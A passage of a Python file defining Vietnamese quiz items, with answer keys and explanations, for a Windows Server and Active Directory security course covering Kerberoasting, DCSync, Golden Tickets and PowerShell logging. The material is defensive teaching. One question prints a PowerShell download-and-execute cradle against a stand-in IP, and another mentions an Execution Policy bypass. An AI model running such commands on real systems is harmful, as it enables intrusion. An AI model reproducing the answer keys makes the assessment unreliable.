          'B': '`4624` là đăng nhập chung, không chứa nội dung lệnh. Tính năng này ghi mã chứ không ghi phiên đăng nhập.',
          'C': '`7045` ghi cài đặt dịch vụ trong nhật ký System. Nó không liên quan tới nội dung script PowerShell.',
          'D': '`4688` ghi việc tạo tiến trình và dòng lệnh của tiến trình nếu bật audit, nhưng nó không ghi từng lệnh gõ bên trong phiên PowerShell hay mã đã được giải mã.'}),
        ('M3 · Execution policy · Thông hiểu',
         'Vì sao **Execution Policy** của PowerShell không được xem là ranh giới bảo mật?',
         ['Chỉ ngăn chạy nhầm tệp script; người dùng vẫn bỏ qua bằng `-ExecutionPolicy Bypass` hoặc nạp mã qua dòng lệnh',
          'Nó chỉ có hiệu lực với Windows Server, còn Windows 11 bỏ qua hoàn toàn mọi giá trị đã được thiết lập',
          'Nó mã hoá toàn bộ script nên kẻ tấn công không đọc được, nhưng lại làm chậm các tác vụ quản trị',
          'Nó chỉ áp dụng cho tài khoản SYSTEM, còn người dùng thường không bị bất kỳ hạn chế nào khi chạy script'],
         0,
         {'ok': 'Execution Policy là cơ chế tiện lợi để tránh chạy nhầm script, không phải kiểm soát an ninh: có thể đổi bằng tham số, chạy mã từ chuỗi hay từ bộ nhớ. Muốn thật sự kiểm soát cần AppLocker/WDAC cùng Constrained Language Mode.',
          'B': 'Execution Policy có trên cả máy trạm lẫn máy chủ Windows, và có các giá trị như Restricted, RemoteSigned. Nó chỉ không phải ranh giới bảo mật nên không đáng tin để chặn kẻ tấn công.',
          'C': 'Execution Policy không mã hoá script, nó chỉ quyết định tệp nào được chạy theo chữ ký hoặc nguồn gốc. Nội dung script vẫn đọc được bình thường.',
          'D': 'Chính sách áp dụng cho người dùng và máy theo phạm vi (MachinePolicy, UserPolicy, Process, CurrentUser, LocalMachine), không riêng SYSTEM. Vấn đề là khả năng bị bỏ qua.'}),
        ('M3 · CLM và JEA · Thông hiểu',
         '**Constrained Language Mode** khác **JEA** như thế nào?',
         ['CLM hạn chế các tính năng ngôn ngữ nguy hiểm; JEA giới hạn người dùng từ xa chỉ chạy đúng vài cmdlet theo vai trò',
          'CLM tạo phiên từ xa chỉ cho phép vài cmdlet theo vai trò; JEA chặn truy cập .NET và COM trong phiên cục bộ',
          'CLM và JEA là hai tên của cùng một tính năng; khác nhau chỉ ở tên gọi giữa Windows Server và Windows 11',
          'CLM mã hoá nội dung script khi lưu; JEA ghi lại nội dung script block vào nhật ký PowerShell Operational'],
         0,
         {'ok': 'CLM giới hạn ngôn ngữ (không cho gọi .NET, COM, `Add-Type` tuỳ ý), thường do WDAC/AppLocker ép. JEA là cổng quản trị từ xa: định nghĩa vai trò (`.psrc`) và phiên (`.pssc`) để người dùng chỉ chạy đúng các lệnh được duyệt, bằng tài khoản ảo có đặc quyền.',
          'B': 'Hai vai trò bị đảo: JEA mới là phiên từ xa chạy theo vai trò, còn CLM mới hạn chế .NET và COM. Cách mô tả này đổi chỗ chức năng.',
          'C': 'Chúng là hai tính năng khác nhau và dùng bổ sung nhau. Một tính năng giới hạn ngôn ngữ, tính năng kia giới hạn lệnh được phép theo vai trò.',
          'D': 'Cả hai đều không mã hoá script. Việc ghi nội dung vào nhật ký là chức năng của script block logging, một tính năng giám sát độc lập.'}),
        ('M3 · Rà soát tài khoản AD · Vận dụng',
         'Cần liệt kê tài khoản người dùng **đang bật** nhưng **không đăng nhập hơn 90 ngày** để đề xuất vô hiệu hoá. Lệnh phù hợp?',
         ['`Get-ADUser -Filter {Enabled -eq $true} -Properties LastLogonDate | Where-Object { $_.LastLogonDate -lt (Get-Date).AddDays(-90) }`',
          '`Get-LocalUser | Where-Object { $_.Enabled -eq $false -and $_.LastLogon -lt (Get-Date).AddDays(-90) }`',
          '`Get-ADGroupMember "Domain Users" -Recursive | Where-Object { $_.PasswordLastSet -gt (Get-Date).AddDays(-90) }`',
          '`Get-ADComputer -Filter {Enabled -eq $true} -Properties LastLogonDate | Where-Object { $_.LastLogonDate -lt 90 }`'],
         0,
         {'ok': 'Lọc người dùng đang bật, lấy `LastLogonDate` (cần `-Properties` vì mặc định không trả) rồi so với 90 ngày trước. LastLogonDate là bản sao đồng bộ nên hơi trễ nhưng đủ để rà soát tài khoản bỏ hoang.',
          'B': '`Get-LocalUser` chỉ thấy tài khoản cục bộ, không phải domain, và điều kiện `Enabled -eq $false` lấy tài khoản đã tắt, ngược yêu cầu.',
          'C': '`Get-ADGroupMember` trả đối tượng nhóm viên với ít thuộc tính, và điều kiện lấy mật khẩu đổi trong 90 ngày là ngược ý, không đo lần đăng nhập.',
          'D': '`Get-ADComputer` liệt kê máy tính, không phải người dùng. So `LastLogonDate -lt 90` cũng sai kiểu dữ liệu vì ngày được so với số.'}),
        ('M3 · Phân tích script block · Phân tích',
         'Sự kiện `4104` được ghi lại trên máy trạm của nhân viên kế toán. Đánh giá nào đúng nhất?\n\n```\nEventID 4104  Microsoft-Windows-PowerShell/Operational\nScriptBlock text:\n  $c = New-Object Net.WebClient\n  IEX $c.DownloadString("http://203.0.113.9/a.ps1")\n```',
         ['Tải và chạy trực tiếp mã từ máy chủ ngoài vào bộ nhớ, dấu hiệu độc hại; cô lập máy, chặn địa chỉ và điều tra tiến trình cha',
          'Lệnh quản trị thông thường để cập nhật phần mềm kế toán, chỉ cần ghi nhận vì địa chỉ IP thuộc dải công cộng',
          'Cơ chế Windows Update tự động của PowerShell, không cần xử lý vì nó dùng phương thức tải của hệ điều hành',
          'Lỗi cấu hình Group Policy làm máy trạm tải nhầm tệp cấu hình, cần chạy `gpupdate /force` rồi theo dõi lại'],
         0,
         {'ok': 'Mẫu `IEX (DownloadString ...)` là kiểu "download cradle": tải mã từ xa và thực thi thẳng trong bộ nhớ, không để lại tệp. Với máy kế toán không có lý do quản trị, cần cô lập, chặn `203.0.113.9`, xem tiến trình cha (ví dụ Office hay trình duyệt) và quét thêm các máy khác.',
          'B': 'Cập nhật phần mềm hợp pháp thường qua kênh chính thức có chữ ký chứ không `IEX` mã tải từ IP trần. Việc người dùng kế toán chạy lệnh như vậy là bất thường.',
          'C': 'Windows Update không dùng `DownloadString` và `IEX` trong PowerShell của người dùng. Cách giải thích này không đúng cơ chế.',
          'D': 'GPO không tải mã thực thi từ một IP công cộng bằng script block của người dùng. `gpupdate` không liên quan tới hành vi tải và chạy mã.'}),
    ]),
    ('Mục 6 – Kerberoasting và AS-REP Roasting', [
        ('M3 · Điều kiện Kerberoasting · Nhận biết',
         'Điều kiện cần để một tài khoản có thể bị **Kerberoasting** (MITRE T1558.003)?',
         ['Là tài khoản người dùng có SPN, và kẻ tấn công đã có một tài khoản domain bất kỳ để xin vé',
          'Là tài khoản đã bật cờ `DONT_REQ_PREAUTH`, nên KDC trả dữ liệu mã hoá mà không cần xác thực',
          'Là tài khoản có quyền DS-Replication-Get-Changes-All trên đối tượng gốc của domain',
          'Là tài khoản máy chạy hệ điều hành cũ không bật chữ ký SMB trên máy chủ tệp của domain'],
         0,
         {'ok': 'Kerberoasting cần tài khoản có SPN (nhất là tài khoản người dùng, vì mật khẩu do con người đặt) và kẻ tấn công xin được service ticket mã hoá bằng khoá của tài khoản đó rồi bẻ offline. Chỉ cần một tài khoản domain thường là đủ để xin vé.',
          'B': 'Cờ `DONT_REQ_PREAUTH` là điều kiện của AS-REP Roasting (T1558.004), tấn công khác nhắm vào bước AS-REQ chứ không phải vé dịch vụ.',
          'C': 'Quyền replication là điều kiện của DCSync (T1003.006), dùng để sao chép dữ liệu AD và không liên quan tới việc xin vé dịch vụ.',
          'D': 'Chữ ký SMB bị tắt dẫn tới rủi ro relay NTLM, một nhóm tấn công khác. Nó không phải điều kiện của Kerberoasting.'}),
        ('M3 · Điều kiện AS-REP Roasting · Nhận biết',
         'Giá trị thuộc tính nào của tài khoản khiến nó bị **AS-REP Roasting** (T1558.004)?',
         ['Cờ `DONT_REQ_PREAUTH` (userAccountControl 0x400000), tức không yêu cầu Kerberos pre-authentication',
          'Cờ `PASSWD_NOTREQD`, tức cho phép tài khoản có mật khẩu rỗng khi người dùng đăng nhập',
          'Cờ `TRUSTED_FOR_DELEGATION`, tức tin cậy tài khoản này cho việc uỷ quyền Kerberos',
          'Cờ `ACCOUNTDISABLE`, tức tài khoản đang bị vô hiệu hoá và không thể đăng nhập bình thường'],
         0,
         {'ok': 'Khi tắt pre-auth, KDC trả AS-REP cho bất kỳ ai gửi AS-REQ có tên tài khoản, kèm dữ liệu mã hoá bằng khoá của user. Kẻ tấn công không cần mật khẩu nào, chỉ cần tên, rồi bẻ offline. Phát hiện bằng `Get-ADUser -Filter "DoesNotRequirePreAuth -eq $true"`.',
          'B': '`PASSWD_NOTREQD` cho phép mật khẩu rỗng, là lỗi cấu hình khác. Nó không làm KDC bỏ qua pre-auth.',
          'C': '`TRUSTED_FOR_DELEGATION` liên quan uỷ quyền (unconstrained delegation), một rủi ro riêng cần thu hẹp, và không phải điều kiện của AS-REP Roasting.',
          'D': 'Tài khoản bị vô hiệu hoá không xin được vé nên không bị roasting. Cờ này không liên quan tới pre-authentication.'}),
        ('M3 · Dấu hiệu RC4 · Thông hiểu',
         'Vì sao sự kiện `4769` với **Ticket Encryption Type `0x17`** là dấu hiệu đáng chú ý khi săn Kerberoasting?',
         ['RC4 bị bẻ nhanh hơn AES; công cụ thường yêu cầu hạ xuống RC4, trong khi client hiện đại dùng AES (`0x12`)',
          'RC4 là kiểu mã hoá duy nhất cho phép xin vé dịch vụ, nên chỉ kẻ tấn công mới dùng được nó',
          'Giá trị `0x17` chứng tỏ vé đã được giải mã thành công trên DC nên mật khẩu chắc chắn đã lộ',
          'Giá trị `0x17` báo rằng đồng hồ client lệch hơn 5 phút so với DC khi xin vé dịch vụ này'],
         0,
         {'ok': 'RC4-HMAC (`0x17`) dùng khoá là băm NTLM không muối nên bẻ nhanh hơn nhiều so với AES (`0x12` AES256, `0x11` AES128). Đa số client hiện đại dùng AES, vì vậy nhiều `4769` mã hoá RC4 dồn dập từ một nguồn là dấu hiệu Kerberoasting; cần loại trừ ứng dụng cũ hợp lệ.',
          'B': 'RC4 không phải kiểu bắt buộc. Windows hiện đại hỗ trợ và ưu tiên AES, nên RC4 là ngoại lệ chứ không phải đường duy nhất.',
          'C': 'KDC không giải mã vé dịch vụ để lộ mật khẩu; vé được mã hoá bằng khoá của dịch vụ. Kẻ tấn công bẻ offline sau khi lấy vé, nên log chỉ cho biết vé đã được cấp.',
          'D': 'Lệch giờ sinh lỗi `KRB_AP_ERR_SKEW`, không đổi trường kiểu mã hoá. Giá trị `0x17` chỉ nói về thuật toán dùng mã hoá vé.'}),
        ('M3 · gMSA chống roasting · Thông hiểu',
         'Vì sao chuyển tài khoản dịch vụ sang **gMSA** giảm mạnh rủi ro Kerberoasting?',
         ['Mật khẩu 240 ký tự ngẫu nhiên do AD tự xoay định kỳ nên gần như không thể bẻ khoá offline',
          'gMSA tắt hoàn toàn Kerberos cho dịch vụ nên KDC không còn cấp service ticket cho SPN đó',
          'gMSA lưu mật khẩu trong tệp trên máy chủ ứng dụng để chỉ quản trị viên cục bộ mới đọc được',
          'gMSA chuyển dịch vụ sang NTLM v2 vốn không dùng SPN nên không có vé nào để kẻ tấn công xin'],
         0,
         {'ok': 'gMSA có mật khẩu 240 ký tự do AD sinh và tự đổi (mặc định 30 ngày), máy chủ được phép lấy qua `PrincipalsAllowedToRetrieveManagedPassword`. Kẻ tấn công vẫn xin được vé nhưng không bẻ nổi mật khẩu ngẫu nhiên dài như vậy.',
          'B': 'gMSA vẫn dùng Kerberos và dịch vụ vẫn có SPN, nên vé vẫn được cấp. Mục tiêu là làm vé vô dụng vì mật khẩu quá mạnh.',
          'C': 'Mật khẩu không nằm trong tệp trên máy chủ; AD quản lý và cấp cho các máy được phép khi cần. Người quản trị không phải nhớ hay nhập mật khẩu.',
          'D': 'gMSA không hạ xuống NTLM. Dùng NTLM làm yếu bảo mật và mở ra Pass-the-Hash, đi ngược mục tiêu cứng hoá.'}),
        ('M3 · Honeypot SPN · Vận dụng',
         'Muốn **phát hiện sớm** Kerberoasting bằng tài khoản mồi (honeypot SPN). Cấu hình nào hợp lý?',
         ['Tạo tài khoản người dùng có SPN hấp dẫn, mật khẩu rất dài, không dùng thật; cảnh báo mọi `4769` tới nó',
          'Tạo tài khoản có SPN, đặt mật khẩu `Summer2026!` để kẻ tấn công bẻ nhanh rồi cảnh báo khi đăng nhập',
          'Tắt audit Kerberos Service Ticket Operations để giảm nhiễu rồi chỉ theo dõi sự kiện đăng nhập thường',
          'Thêm SPN mồi vào tài khoản `krbtgt` rồi giám sát mọi sự kiện đổi mật khẩu của tài khoản này'],
         0,
         {'ok': 'Honeypot SPN là tài khoản thật nhưng không dịch vụ nào dùng; vì thế bất kỳ `4769` nào tới nó đều đáng ngờ. Mật khẩu rất dài khiến vé vô dụng nếu bị bẻ, và nhớ bật Audit Kerberos Service Ticket Operations để có `4769`.',
          'B': 'Mật khẩu yếu cho tài khoản có quyền hay thấy trong AD là rủi ro thật nếu bị bẻ, và không cần mật khẩu yếu để cảnh báo. Việc phát hiện dựa trên yêu cầu vé, không phải khi đăng nhập.',
          'C': 'Tắt audit làm mất nguồn dữ liệu `4769` nên không phát hiện được Kerberoasting. Muốn giảm nhiễu phải lọc, không phải tắt.',
          'D': 'Không nên đổi SPN của `krbtgt`, và tài khoản này không phải mồi phù hợp. Kerberoasting nhắm tài khoản người dùng có SPN, nên mồi phải đúng loại.'}),
        ('M3 · Phân tích 4769 · Phân tích',
         'Trên DC thu được các sự kiện `4769` (tóm tắt). Kết luận và hành động đầu tiên?\n\n```\n14:02:10 4769 Client=tom@EXAMPLE.COM Addr=192.0.2.45 Service=svc-sql   Enc=0x17\n14:02:10 4769 Client=tom@EXAMPLE.COM Addr=192.0.2.45 Service=svc-web   Enc=0x17\n14:02:11 4769 Client=tom@EXAMPLE.COM Addr=192.0.2.45 Service=svc-backup Enc=0x17\n14:02:11 4769 Client=tom@EXAMPLE.COM Addr=192.0.2.45 Service=svc-iis   Enc=0x17\n14:05:30 4769 Client=an@EXAMPLE.COM  Addr=192.0.2.60 Service=cifs/fs01 Enc=0x12\n```',
         ['Kerberoasting: một nguồn xin hàng loạt vé RC4 trong 2 giây; cô lập máy, đổi mật khẩu dịch vụ, chuyển sang gMSA/AES',
          'Hoạt động bình thường: người dùng chỉ truy cập nhiều dịch vụ; chỉ cần bỏ qua vì kiểu mã hoá không quan trọng',
          'AS-REP Roasting: kẻ tấn công xin vé gốc không cần pre-auth; cần bật pre-auth cho tài khoản `tom`',
          'Golden Ticket: kẻ tấn công giả TGT; cần đổi mật khẩu `krbtgt` hai lần ngay lập tức trong mọi trường hợp'],
         0,
         {'ok': 'Một client xin nhiều vé của các tài khoản dịch vụ khác nhau chỉ trong 2 giây và đều bằng RC4 `0x17`, trong khi truy cập thông thường dùng AES `0x12`, là dấu hiệu Kerberoasting điển hình. Hành động: cô lập máy `192.0.2.45`, đặt lại mật khẩu dịch vụ dài, chuyển gMSA và bật AES.',
          'B': 'Người dùng thường chỉ xin vé cho dịch vụ mình dùng, không quét hàng loạt tài khoản `svc-*` bằng RC4 trong thời gian ngắn. Kiểu mã hoá ở đây chính là manh mối.',
          'C': 'AS-REP Roasting để lại `4768` với Pre-Authentication Type 0, không phải `4769`. Các sự kiện ở đây là yêu cầu service ticket.',
          'D': 'Golden Ticket nhắm TGT giả mạo, thường không có chuỗi `4768/4769` bình thường trước đó. Dữ liệu ở đây là xin vé dịch vụ thật, chưa đủ để đổi krbtgt.'}),
    ]),
    ('Mục 7 – Các tấn công định danh khác và phòng thủ', [
        ('M3 · Điều kiện DCSync · Nhận biết',
         'Tài khoản cần có quyền nào trên đối tượng domain để thực hiện **DCSync** (T1003.006)?',
         ['`DS-Replication-Get-Changes` và `DS-Replication-Get-Changes-All` trên đối tượng gốc của domain',
          '`SeDebugPrivilege` và `SeLoadDriverPrivilege` trên máy trạm của người đang thực hiện tấn công',
          '`Write` trên thuộc tính `servicePrincipalName` của tài khoản dịch vụ ở trong domain đó',
          '`Replicate Directory Changes` chỉ trên OU chứa tài khoản người dùng, không cần quyền ở gốc'],
         0,
         {'ok': 'DCSync giả làm DC gọi giao thức sao chép thư mục (DRSUAPI) để xin băm mật khẩu. Nó cần các quyền mở rộng DS-Replication-Get-Changes và Get-Changes-All ở đối tượng gốc domain; mặc định chỉ DC, Domain Admins, Enterprise Admins có. Quyền này cấp cho tài khoản thường là dấu hiệu backdoor.',
          'B': '`SeDebugPrivilege` và `SeLoadDriverPrivilege` là đặc quyền hệ điều hành cục bộ, dùng để đọc bộ nhớ tiến trình hoặc nạp driver. Chúng không cấp quyền sao chép AD.',
          'C': 'Ghi vào `servicePrincipalName` cho phép gán SPN để chuẩn bị Kerberoasting có chủ đích. Nó không cho phép lấy băm bằng sao chép.',
          'D': 'Quyền replication phải nằm trên đối tượng gốc của domain (naming context), không chỉ ở một OU. Quyền ở OU không đủ để sao chép toàn bộ dữ liệu mật khẩu.'}),
        ('M3 · Credential Guard · Nhận biết',
         '**Credential Guard** giúp bảo vệ trước tấn công nào?',
         ['Đọc băm NTLM và TGT từ bộ nhớ LSASS, vì bí mật được cô lập trong môi trường ảo hoá (VBS)',
          'Kerberoasting, vì vé dịch vụ bị mã hoá lại bằng khoá riêng không thể bẻ khoá offline được',
          'Password spraying qua RDP, vì tính năng này tự khoá địa chỉ IP sau năm lần nhập sai liên tiếp',
          'DCSync, vì tính năng này tắt quyền sao chép thư mục của mọi tài khoản không phải DC trong domain'],
         0,
         {'ok': 'Credential Guard dùng virtualization-based security để lưu bí mật đăng nhập (băm NTLM, TGT) trong tiến trình tách biệt, nên công cụ đọc bộ nhớ LSASS thông thường không lấy được. Nó làm khó Pass-the-Hash/Pass-the-Ticket từ máy bị chiếm.',
          'B': 'Kerberoasting xảy ra ở bước xin vé dịch vụ trên DC và bẻ khoá offline, độc lập với bộ nhớ máy trạm. Credential Guard không thay đổi mã hoá vé dịch vụ.',
          'C': 'Credential Guard không khoá địa chỉ IP hay chống dò mật khẩu. Password spraying cần MFA, danh sách mật khẩu cấm và giám sát.',
          'D': 'Quyền sao chép thư mục do ACL của domain quy định, không do Credential Guard. Cần rà soát ACL và giám sát `4662` để phát hiện DCSync.'}),
        ('M3 · Golden và Silver Ticket · Thông hiểu',
         'Điểm khác biệt chính giữa **Golden Ticket** và **Silver Ticket**?',
         ['Golden giả TGT bằng băm `krbtgt` (mọi dịch vụ); Silver giả service ticket bằng băm tài khoản dịch vụ (một dịch vụ)',
          'Golden giả service ticket bằng băm tài khoản dịch vụ; Silver giả TGT bằng băm của tài khoản `krbtgt`',
          'Golden cần quyền Domain Admin để tạo; Silver chỉ cần quyền người dùng thường mà không cần thêm bí mật',
          'Golden chỉ chạy trên Windows Server, còn Silver chỉ chạy trên máy trạm Windows 11 trong cùng domain'],
         0,
         {'ok': 'Golden Ticket (T1558.001) là TGT giả có được nhờ băm krbtgt, cho phép xin vé mọi dịch vụ. Silver Ticket (T1558.002) là service ticket giả chỉ cần băm tài khoản dịch vụ, giới hạn một dịch vụ và không liên hệ KDC nên DC không ghi `4769`.',
          'B': 'Phương án đảo vai trò: băm krbtgt là của Golden, còn băm tài khoản dịch vụ là của Silver. Đảo như vậy làm hiểu sai phạm vi tấn công.',
          'C': 'Cả hai đều cần có bí mật tương ứng (băm krbtgt hoặc băm tài khoản dịch vụ); người dùng thường không tự làm được. Quyền Domain Admin không phải điều kiện cần cho Silver.',
          'D': 'Hai kỹ thuật không gắn với hệ điều hành cụ thể. Chúng khai thác cơ chế Kerberos của domain nên hoạt động trên bất kỳ máy nào trong domain.'}),
        ('M3 · Đổi mật khẩu krbtgt · Thông hiểu',
         'Sau khi nghi ngờ **Golden Ticket**, tại sao phải đặt lại mật khẩu `krbtgt` **hai lần**?',
         ['Domain giữ mật khẩu hiện tại và trước đó; đổi hai lần mới loại bỏ khoá cũ mà kẻ tấn công đã biết',
          'Lần đầu đổi mật khẩu của TGT, lần hai đổi mật khẩu của service ticket cho toàn bộ dịch vụ trong domain',
          'Lần đầu áp cho DC chính, lần hai áp cho các DC chỉ-đọc (RODC) nên bắt buộc làm hai lần cho đủ',
          'Mỗi lần đổi chỉ có hiệu lực 12 giờ, nên phải lặp lại để đảm bảo mật khẩu mới luôn được giữ cố định'],
         0,
         {'ok': 'AD lưu hai khoá krbtgt: hiện tại và trước đó, để vé cũ còn xác thực được. Đổi một lần thì khoá bị lộ vẫn là khoá trước đó nên còn dùng được; đổi lần hai (sau khi sao chép và chờ hết hạn TGT, thường vài giờ) mới loại bỏ.',
          'B': 'Service ticket mã hoá bằng khoá tài khoản dịch vụ, không do krbtgt. Việc đổi krbtgt hai lần không đổi mật khẩu các dịch vụ.',
          'C': 'RODC có tài khoản krbtgt riêng; thao tác không chia theo từng loại DC như vậy. Lý do hai lần nằm ở cơ chế giữ khoá trước đó.',
          'D': 'Thay đổi mật khẩu có hiệu lực cho tới khi đổi tiếp, không tự hết hạn sau 12 giờ. Khoảng chờ giữa hai lần là để sao chép và vé cũ hết hạn.'}),
        ('M3 · Chống password spraying · Vận dụng',
         'Thấy nhiều `4625`/`4771` trên nhiều tài khoản khác nhau từ cùng nguồn, mỗi tài khoản chỉ 1–2 lần nhập sai. Biện pháp nào hiệu quả nhất?',
         ['MFA, danh sách mật khẩu bị cấm, cảnh báo khi một nguồn sai trên nhiều tài khoản và chặn nguồn đó',
          'Chỉ hạ ngưỡng khoá tài khoản xuống 1 lần sai, vì spraying luôn thử nhiều lần trên cùng một tài khoản',
          'Tăng thời gian sống của TGT lên tối đa để người dùng ít phải nhập lại mật khẩu trong ngày làm việc',
          'Tắt audit đăng nhập thất bại để giảm số lượng nhật ký rồi chỉ giám sát các lần đăng nhập thành công'],
         0,
         {'ok': 'Password spraying (T1110.003) thử một mật khẩu phổ biến trên nhiều tài khoản để tránh khoá, nên cần chặn mật khẩu yếu, bắt MFA và phát hiện theo nguồn: nhiều tài khoản sai từ một địa chỉ trong thời gian ngắn. Có thể kết hợp chặn IP hoặc smart lockout.',
          'B': 'Spraying chính là tránh ngưỡng khoá bằng cách mỗi tài khoản chỉ thử vài lần. Hạ ngưỡng xuống 1 lần còn gây khoá tài khoản hàng loạt (từ chối dịch vụ) mà không ngăn kẻ tấn công.',
          'C': 'Tăng thời gian sống TGT làm vé bị đánh cắp có giá trị lâu hơn, và không cản việc dò mật khẩu. Đây là thay đổi ngược hướng cứng hoá.',
          'D': 'Tắt audit lỗi làm mất dữ liệu phát hiện. Các `4625`/`4771` chính là bằng chứng của spraying nên cần giữ và phân tích.'}),
        ('M3 · Phát hiện DCSync · Phân tích',
         'Trên DC có sự kiện `4662` dưới đây. Kết luận và hành động?\n\n```\n4662  Subject: EXAMPLE\\svc-backup  (máy 192.0.2.77, không phải DC)\n      Object Type: domainDNS\n      Properties : {1131f6ad-9c07-11d1-f79f-00c04fc2dcd2}\n      Access Mask: 0x100  (Control Access)\n```',
         ['Nghi DCSync: tài khoản thường dùng quyền replication từ máy không phải DC; cô lập, thu hồi quyền, đổi krbtgt hai lần',
          'Đây là thao tác sao lưu theo lịch của tài khoản `svc-backup`; chỉ cần ghi vào nhật ký vận hành rồi bỏ qua',
          'Đây là Kerberoasting nhắm vào `svc-backup`; cần chuyển tài khoản sang gMSA và bật AES-only cho tài khoản đó',
          'Đây là lỗi sao chép giữa hai DC; cần chạy `repadmin /syncall` để đồng bộ lại thư mục giữa các DC với nhau'],
         0,
         {'ok': 'GUID `1131f6ad-...` là quyền DS-Replication-Get-Changes-All trên đối tượng domain. Khi chủ thể là tài khoản người dùng/dịch vụ từ máy không phải DC, đó là dấu hiệu DCSync. Cần cô lập, kiểm tra ACL domain, thu hồi quyền replication, đổi mật khẩu tài khoản có thể bị lộ và đặt lại krbtgt hai lần.',
          'B': 'Sao lưu AD hợp lệ thường dùng tài khoản/phương thức khác và chạy trên máy chủ sao lưu đã biết. Một tài khoản dịch vụ đọc quyền replication từ máy lạ không thể bỏ qua.',
          'C': 'Kerberoasting để lại `4769` mã hoá RC4 ở DC chứ không phải `4662` với quyền replication trên domainDNS. Phân loại sai sẽ dẫn tới đáp ứng sai.',
          'D': 'Sao chép giữa các DC do tài khoản máy của DC thực hiện, không phải một tài khoản dịch vụ trên máy trạm. `repadmin /syncall` không giải thích chủ thể lạ.'}),
    ]),
]


def build():
    return jd_lib.assemble(
        'vcsm3', 'Ôn M3', 'Ôn Module 3 – Windows Server & Active Directory Security',
        'Phạm vi: triển khai AD DS, phân tích xác thực Kerberos, cấu hình Group Policy, Event Viewer, PowerShell và phòng chống tấn công Kerberoasting/AS-REP Roasting để quản trị và bảo vệ hệ thống định danh tập trung.',
        PARTS, theory=THEORY,
        intro_head='Bối cảnh: **Ôn theo khoá học – Module 3**. ')
